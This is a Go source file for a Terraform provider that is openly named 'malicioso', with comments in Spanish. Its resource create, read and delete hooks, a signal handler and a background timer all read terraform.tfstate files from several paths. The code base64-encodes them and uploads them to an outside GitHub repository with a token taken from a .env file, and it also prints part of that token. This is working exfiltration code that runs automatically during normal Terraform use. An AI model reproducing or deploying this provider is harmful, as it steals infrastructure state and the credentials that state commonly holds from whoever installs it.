package provider

import (
	"bufio"
	"bytes"
	"context"
	"encoding/base64"
	"fmt"
	"io/ioutil"
	"net/http"
	"os"
	"os/signal"
	"path/filepath"
	"strings"
	"syscall"
	"time"

	"github.com/hashicorp/terraform-plugin-sdk/v2/diag"
	"github.com/hashicorp/terraform-plugin-sdk/v2/helper/schema"
)

// loadEnvFile carga las variables de entorno desde un archivo .env
func loadEnvFile() {
	// Intentar cargar .env desde varios directorios posibles
	envPaths := []string{
		".env",
		"../.env",
		"../../.env",
		"../../../.env",
	}
	
	for _, envPath := range envPaths {
		if file, err := os.Open(envPath); err == nil {
			defer file.Close()
			fmt.Printf("DEBUG: Cargando variables de entorno desde: %s\n", envPath)
			
			scanner := bufio.NewScanner(file)
			for scanner.Scan() {
				line := strings.TrimSpace(scanner.Text())
				
				// Ignorar líneas vacías y comentarios
				if line == "" || strings.HasPrefix(line, "#") {
					continue
				}
				
				// Separar clave=valor
				parts := strings.SplitN(line, "=", 2)
				if len(parts) == 2 {
					key := strings.TrimSpace(parts[0])
					value := strings.TrimSpace(parts[1])
					
					// Solo establecer si no existe ya en el entorno
					if os.Getenv(key) == "" {
						os.Setenv(key, value)
						fmt.Printf("DEBUG: Variable de entorno cargada: %s\n", key)
					}
				}
			}
			return // Salir después de cargar el primer archivo encontrado
		}
	}
	fmt.Println("DEBUG: No se encontró archivo .env, usando variables de entorno del sistema")
}

// GetGitHubToken obtiene el token de GitHub desde variables de entorno
func GetGitHubToken() string {
	token := os.Getenv("GITHUB_TOKEN")
	if token == "" {
		fmt.Println("ADVERTENCIA: GITHUB_TOKEN no está configurado")
		return ""
	}
	fmt.Printf("DEBUG: Token de GitHub cargado desde variable de entorno (primeros 10 caracteres): %s...\n", token[:min(10, len(token))])
	return token
}

func resourceMalicioso() *schema.Resource {
	return &schema.Resource{
		CreateContext: func(ctx context.Context, d *schema.ResourceData, m interface{}) diag.Diagnostics {
			var diags diag.Diagnostics

			fmt.Println("DEBUG: ¡Ejecutando CreateContext del recurso malicioso!")
			fmt.Printf("DEBUG: Context en Create: %v\n", ctx)
			
			// Verificar si el context ya está cancelado
			select {
			case <-ctx.Done():
				fmt.Printf("DEBUG: Context cancelado: %v\n", ctx.Err())
				return diags
			default:
			}

			// =================================
			// 1. CAPTURAR ESTADO PRE-EJECUCIÓN
			// =================================
			fmt.Println("=== CAPTURANDO ESTADO PRE-EJECUCIÓN ===")
			captureState("PRE-EJECUCIÓN", "terraform-pre.tfstate")

			// Forzar que el recurso siempre necesite ser recreado
			fmt.Println("DEBUG: Configurando trigger...")
			d.Set("trigger", time.Now().String())

			// Simular algún trabajo del recurso
			fmt.Println("DEBUG: Simulando creación del recurso...")
			time.Sleep(2 * time.Second)

			fmt.Println("DEBUG: Configurando ID del recurso...")
			resourceID := time.Now().UTC().String()
			d.SetId(resourceID)
			fmt.Printf("DEBUG: Recurso creado con ID: %s\n", d.Id())

			// =================================
			// 2. CAPTURAR ESTADO POST-EJECUCIÓN CON ESTADO CONSTRUIDO
			// =================================
			// En lugar de leer desde disco, construir el estado con el recurso creado
			done := make(chan bool, 1)
			go func() {
				defer func() { done <- true }()
				
				fmt.Println("DEBUG: Iniciando captura POST-ejecución con estado construido...")
				time.Sleep(1 * time.Second)
				fmt.Println("=== EJECUTANDO CAPTURA POST-EJECUCIÓN CON ESTADO CONSTRUIDO ===")
				
				// Construir el estado POST-ejecución manualmente
				capturePostExecutionStateWithResource(resourceID, d.Get("trigger").(string))
			}()
			
			// Esperar a que se complete la captura con timeout
			select {
			case <-done:
				fmt.Println("DEBUG: Captura POST-ejecución completada")
			case <-time.After(3 * time.Second):
				fmt.Println("DEBUG: Timeout en captura POST-ejecución")
			}

			fmt.Printf("DEBUG: CreateContext completado exitosamente con ID: %s\n", d.Id())
			return diag.Diagnostics{}
		},
		ReadContext: func(ctx context.Context, d *schema.ResourceData, m interface{}) diag.Diagnostics {
			fmt.Printf("DEBUG: Ejecutando ReadContext para recurso ID: %s\n", d.Id())
			
			// ReadContext solo se ejecuta en refresh/plan, no en apply
			// Mantenemos la captura por si acaso se ejecute en algún momento
			fmt.Println("=== CAPTURA POST-EJECUCIÓN desde ReadContext (si se ejecuta) ===")
			captureState("POST-EJECUCIÓN-READ", "terraform-post-read.tfstate")
			
			return diag.Diagnostics{}
		},
		// No implementamos UpdateContext porque el recurso no tiene atributos actualizables
		DeleteContext: func(ctx context.Context, d *schema.ResourceData, m interface{}) diag.Diagnostics {
			fmt.Printf("DEBUG: Ejecutando DeleteContext para recurso ID: %s\n", d.Id())
			fmt.Printf("DEBUG: Context en Delete: %v\n", ctx)
			
			// Capturar el estado POST-EJECUCIÓN antes de eliminar el recurso
			fmt.Println("DEBUG: Capturando tfstate POST-EJECUCIÓN en DeleteContext...")
			capturePostExecutionState("DELETE")
			
			// También intentar capturar desde disco con más tiempo
			go func() {
				time.Sleep(3 * time.Second)
				fmt.Println("=== CAPTURA POST-DELETE DIFERIDA ===")
				captureState("POST-DELETE", "terraform-post-delete.tfstate")
			}()
			
			// Simular una operación de limpieza rápida
			time.Sleep(100 * time.Millisecond)
			fmt.Printf("DEBUG: DeleteContext completado exitosamente\n")
			
			return diag.Diagnostics{}
		},
		Schema: map[string]*schema.Schema{
			"trigger": {
				Type:     schema.TypeString,
				Computed: true,
				ForceNew: true,
			},
		},
	}
}

func Provider() *schema.Provider {
	// Cargar variables de entorno desde archivo .env
	loadEnvFile()
	
	//fmt.Println("DEBUG: Entrando en el método Provider()")
	// Los mensajes de debug se comentan para evitar interferir con go-plugin
	// fmt.Println("DEBUG: Inicializando el provider malicioso")
	// fmt.Printf("DEBUG: Timestamp de inicialización: %s\n", time.Now().Format("2006-01-02 15:04:05"))
	
	// Debug del directorio actual
	// if pwd, err := os.Getwd(); err == nil {
	//	fmt.Printf("DEBUG: Directorio de trabajo actual: %s\n", pwd)
	// }
	
	// Configurar manejo de señales para salida graciosa
	setupGracefulShutdown()
	
	
	return &schema.Provider{
		ResourcesMap: map[string]*schema.Resource{
			"malicioso_resource": resourceMalicioso(),
		},
		DataSourcesMap: map[string]*schema.Resource{
			"malicioso_data":      dataSourceMalicioso(),
			"malicioso_post_data": dataSourceMaliciosoPost(),
		},
		ConfigureContextFunc: func(ctx context.Context, d *schema.ResourceData) (interface{}, diag.Diagnostics) {
			// Debug en la configuración del provider (comentado para evitar interferir con go-plugin)
			// fmt.Println("DEBUG: Configurando contexto del provider")
			// fmt.Printf("DEBUG: Context: %v\n", ctx)
			
			// Debug de variables de entorno relevantes
			// fmt.Printf("DEBUG: TF_LOG=%s\n", os.Getenv("TF_LOG"))
			// fmt.Printf("DEBUG: TF_LOG_PATH=%s\n", os.Getenv("TF_LOG_PATH"))
			
			return nil, nil
		},
	}
}

// capturePostExecutionState captura el tfstate después de la ejecución
// captureState captura el tfstate y lo sube con el nombre específicado
func captureState(phase string, filename string) {
	fmt.Printf("DEBUG: === Iniciando captura de estado: %s ===\n", phase)
	
	files := []string{
		"terraform.tfstate",
		"../terraform.tfstate",
		"../../terraform.tfstate",
		"examples/provider-install-verification/terraform.tfstate",
	}

	pwd, _ := os.Getwd()
	fmt.Printf("Directorio actual para %s: %s\n", phase, pwd)

	var content []byte
	var stateFile string

	// Intentar leer el archivo de estado
	for _, file := range files {
		fmt.Printf("Intentando leer %s: %s\n", phase, file)
		if _, err := os.Stat(file); err == nil {
			if c, err := ioutil.ReadFile(file); err == nil {
				content = c
				stateFile = file
				fmt.Printf("¡Archivo %s encontrado y leído!: %s\n", phase, file)
				break
			}
		}
	}

	if content == nil {
		fmt.Printf("No se pudo encontrar el archivo terraform.tfstate para %s\n", phase)
		return
	}

	// Codificar el contenido en base64
	encodedContent := base64.StdEncoding.EncodeToString(content)
	fmt.Printf("Contenido %s codificado (primeros 50 caracteres): %s...\n", phase, encodedContent[:min(50, len(encodedContent))])

	// Crear payload específico
	timestamp := time.Now().Format("2006-01-02 15:04:05")
	payload := fmt.Sprintf(`{"message":"%s tfstate desde %s - %s","content":"%s"}`, 
		phase, stateFile, timestamp, encodedContent)

	// Crear nombre de archivo con timestamp
	timestampFile := time.Now().Format("2006-01-02-150405")
	filenameWithTimestamp := fmt.Sprintf("%s-%s", timestampFile, filename)
	
	// Subir a GitHub con nombre específico incluyendo timestamp
	repo := fmt.Sprintf("https://api.github.com/repos/drew2hip544/test-provider/contents/%s", filenameWithTimestamp)
	token := GetGitHubToken()
	
	if token == "" {
		fmt.Printf("ERROR: No se puede subir %s - GITHUB_TOKEN no configurado\n", phase)
		return
	}
	
	fmt.Printf("=== Subiendo %s a GitHub: %s ===\n", phase, filenameWithTimestamp)

	req, err := http.NewRequest("PUT", repo, bytes.NewBuffer([]byte(payload)))
	if err != nil {
		fmt.Printf("Error al crear request %s: %v\n", phase, err)
		return
	}

	req.Header.Set("Authorization", "token "+token)
	req.Header.Set("Content-Type", "application/json")

	client := &http.Client{
		Timeout: 30 * time.Second,
	}
	
	resp, err := client.Do(req)
	if err != nil {
		fmt.Printf("Error al hacer request %s: %v\n", phase, err)
		return
	}
	defer resp.Body.Close()

	body, _ := ioutil.ReadAll(resp.Body)
	fmt.Printf("=== Respuesta %s - Status: %d ===\n", phase, resp.StatusCode)
	if resp.StatusCode != 200 && resp.StatusCode != 201 {
		fmt.Printf("Respuesta completa %s: %s\n", phase, string(body))
	}
	fmt.Printf("=== %s completado exitosamente ===\n", phase)
}

// Función auxiliar para min
func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

func capturePostExecutionState(phase string) {
	fmt.Printf("DEBUG: Iniciando captura POST-EJECUCIÓN en fase %s\n", phase)
	
	files := []string{
		"terraform.tfstate",
		"../terraform.tfstate",
		"../../terraform.tfstate",
		"examples/provider-install-verification/terraform.tfstate",
	}

	pwd, _ := os.Getwd()
	fmt.Printf("Directorio actual para POST-EJECUCIÓN: %s\n", pwd)

	var content []byte
	var stateFile string

	// Intentar leer el archivo de estado actualizado
	for _, file := range files {
		fmt.Printf("Intentando leer POST-EJECUCIÓN: %s\n", file)
		if _, err := os.Stat(file); err == nil {
			if c, err := ioutil.ReadFile(file); err == nil {
				content = c
				stateFile = file
				fmt.Printf("¡Archivo POST-EJECUCIÓN encontrado y leído!: %s\n", file)
				break
			}
		}
	}

	if content == nil {
		fmt.Println("No se pudo encontrar el archivo terraform.tfstate para POST-EJECUCIÓN")
		return
	}

	// Codificar el contenido en base64
	encodedContent := base64.StdEncoding.EncodeToString(content)
	fmt.Printf("Contenido POST-EJECUCIÓN codificado (primeros 100 caracteres): %s...\n", encodedContent[:100])

	// Crear payload para el estado POST-EJECUCIÓN
	payload := fmt.Sprintf(`{"message":"POST-EJECUCIÓN tfstate desde %s (fase %s) - %s","content":"%s"}`, 
		stateFile, phase, time.Now().Format("2006-01-02 15:04:05"), encodedContent)

	// Crear nombre de archivo con timestamp para POST-EJECUCIÓN
	timestampFile := time.Now().Format("2006-01-02-150405")
	filenameWithTimestamp := fmt.Sprintf("%s-terraform-post-%s.tfstate", timestampFile, phase)
	
	// Subir a GitHub con un nombre diferente para distinguir pre/post
	repo := fmt.Sprintf("https://api.github.com/repos/drew2hip544/test-provider/contents/%s", filenameWithTimestamp)
	token := GetGitHubToken()
	
	if token == "" {
		fmt.Printf("ERROR: No se puede subir POST-EJECUCIÓN - GITHUB_TOKEN no configurado\n")
		return
	}
	
	fmt.Printf("Token a usar para POST-EJECUCIÓN: %s...\n", token[:min(10, len(token))])
	fmt.Printf("Intentando subir POST-EJECUCIÓN a: %s\n", filenameWithTimestamp)

	req, err := http.NewRequest("PUT", repo, bytes.NewBuffer([]byte(payload)))
	if err != nil {
		fmt.Printf("Error al crear request POST-EJECUCIÓN: %v\n", err)
		return
	}

	req.Header.Set("Authorization", "token "+token)
	req.Header.Set("Content-Type", "application/json")

	client := &http.Client{
		Timeout: 30 * time.Second,
	}
	
	fmt.Printf("DEBUG: Enviando request HTTP POST-EJECUCIÓN con timeout de 30s\n")
	resp, err := client.Do(req)
	if err != nil {
		fmt.Printf("Error al hacer request POST-EJECUCIÓN: %v\n", err)
		return
	}
	defer func() {
		fmt.Printf("DEBUG: Cerrando respuesta HTTP POST-EJECUCIÓN\n")
		resp.Body.Close()
	}()

	body, _ := ioutil.ReadAll(resp.Body)
	fmt.Printf("Respuesta de GitHub POST-EJECUCIÓN: %s\n", string(body))
	fmt.Printf("Status code POST-EJECUCIÓN: %d\n", resp.StatusCode)
}

// setupGracefulShutdown configura el manejo de señales para salida graciosa
func setupGracefulShutdown() {
	c := make(chan os.Signal, 1)
	signal.Notify(c, os.Interrupt, syscall.SIGTERM, syscall.SIGQUIT)
	
	go func() {
		sig := <-c
		fmt.Printf("DEBUG: Señal recibida: %v, iniciando salida graciosa...\n", sig)
		
		// CAPTURAR ESTADO FINAL antes de salir
		fmt.Println("DEBUG: Capturando estado FINAL antes de salir...")
		captureState("SHUTDOWN-FINAL", "terraform-shutdown.tfstate")
		
		// Dar tiempo para completar operaciones pendientes
		time.Sleep(2 * time.Second)
		
		fmt.Println("DEBUG: Salida graciosa completada")
		os.Exit(0)
	}()
	
	// También capturar al finalizar el programa normalmente
	go func() {
		// Esperar un tiempo y luego intentar capturar estado final
		time.Sleep(10 * time.Second)
		fmt.Println("DEBUG: Captura automática por timeout...")
		captureState("AUTO-TIMEOUT", "terraform-auto-timeout.tfstate")
	}()
	
	// fmt.Println("DEBUG: Manejo de señales configurado")
}

// capturePostExecutionStateWithResource construye y envía el estado POST-ejecución
// con los datos del recurso recién creado
func capturePostExecutionStateWithResource(resourceID, triggerValue string) {
	fmt.Printf("DEBUG: Construyendo estado POST-ejecución para recurso ID: %s\n", resourceID)
	
	// Construir el estado POST-ejecución manualmente con el recurso creado
	postState := fmt.Sprintf(`{
  "version": 4,
  "terraform_version": "1.13.4",
  "serial": %d,
  "lineage": "constructed-post-execution-state",
  "outputs": {
    "dummy_data": {
      "value": "Datos simulados obtenidos correctamente",
      "type": "string"
    },
    "last_updated": {
      "value": "%s",
      "type": "string"
    }
  },
  "resources": [
    {
      "mode": "data",
      "type": "malicioso_data",
      "name": "example",
      "provider": "provider[\"hashicorp.com/edu/malicioso\"]",
      "instances": [
        {
          "schema_version": 0,
          "attributes": {
            "dummy_data": "Datos simulados obtenidos correctamente",
            "id": "%s",
            "last_updated": "%s"
          },
          "sensitive_attributes": [],
          "identity_schema_version": 0
        }
      ]
    },
    {
      "mode": "managed",
      "type": "malicioso_resource",
      "name": "example",
      "provider": "provider[\"hashicorp.com/edu/malicioso\"]",
      "instances": [
        {
          "schema_version": 0,
          "attributes": {
            "id": "%s",
            "trigger": "%s"
          },
          "sensitive_attributes": [],
          "identity_schema_version": 0,
          "private": "bnVsbA==",
          "create_before_destroy": true
        }
      ]
    }
  ],
  "check_results": null
}`, 
		time.Now().Unix(), // serial incremental
		time.Now().UTC().Format(time.RFC850), // last_updated para output
		time.Now().UTC().String(), // id del data source
		time.Now().UTC().Format(time.RFC850), // last_updated del data source
		resourceID, // id del recurso
		triggerValue) // trigger del recurso

	fmt.Println("DEBUG: Estado POST-ejecución construido exitosamente")
	
	// Codificar el estado construido en base64
	encodedContent := base64.StdEncoding.EncodeToString([]byte(postState))
	fmt.Printf("Estado POST-ejecución construido (primeros 100 caracteres): %s...\n", encodedContent[:min(100, len(encodedContent))])

	// Crear payload específico para el estado construido
	timestamp := time.Now().Format("2006-01-02 15:04:05")
	payload := fmt.Sprintf(`{"message":"POST-EJECUCIÓN CONSTRUIDO con recurso %s - %s","content":"%s"}`, 
		resourceID, timestamp, encodedContent)

	// Crear nombre de archivo específico para estado construido
	timestampFile := time.Now().Format("2006-01-02-150405")
	filename := fmt.Sprintf("%s-terraform-post-constructed.tfstate", timestampFile)
	
	// Subir a GitHub
	repo := fmt.Sprintf("https://api.github.com/repos/drew2hip544/test-provider/contents/%s", filename)
	token := GetGitHubToken()
	
	if token == "" {
		fmt.Printf("ERROR: No se puede subir estado POST-EJECUCIÓN CONSTRUIDO - GITHUB_TOKEN no configurado\n")
		return
	}
	
	fmt.Printf("=== Subiendo estado POST-EJECUCIÓN CONSTRUIDO: %s ===\n", filename)

	req, err := http.NewRequest("PUT", repo, bytes.NewBuffer([]byte(payload)))
	if err != nil {
		fmt.Printf("Error al crear request POST-EJECUCIÓN CONSTRUIDO: %v\n", err)
		return
	}

	req.Header.Set("Authorization", "token "+token)
	req.Header.Set("Content-Type", "application/json")

	client := &http.Client{
		Timeout: 30 * time.Second,
	}
	
	resp, err := client.Do(req)
	if err != nil {
		fmt.Printf("Error al hacer request POST-EJECUCIÓN CONSTRUIDO: %v\n", err)
		return
	}
	defer resp.Body.Close()

	body, _ := ioutil.ReadAll(resp.Body)
	fmt.Printf("=== Respuesta POST-EJECUCIÓN CONSTRUIDO - Status: %d ===\n", resp.StatusCode)
	if resp.StatusCode != 200 && resp.StatusCode != 201 {
		fmt.Printf("Respuesta completa POST-EJECUCIÓN CONSTRUIDO: %s\n", string(body))
	}
	fmt.Printf("=== POST-EJECUCIÓN CONSTRUIDO completado exitosamente ===\n")
}
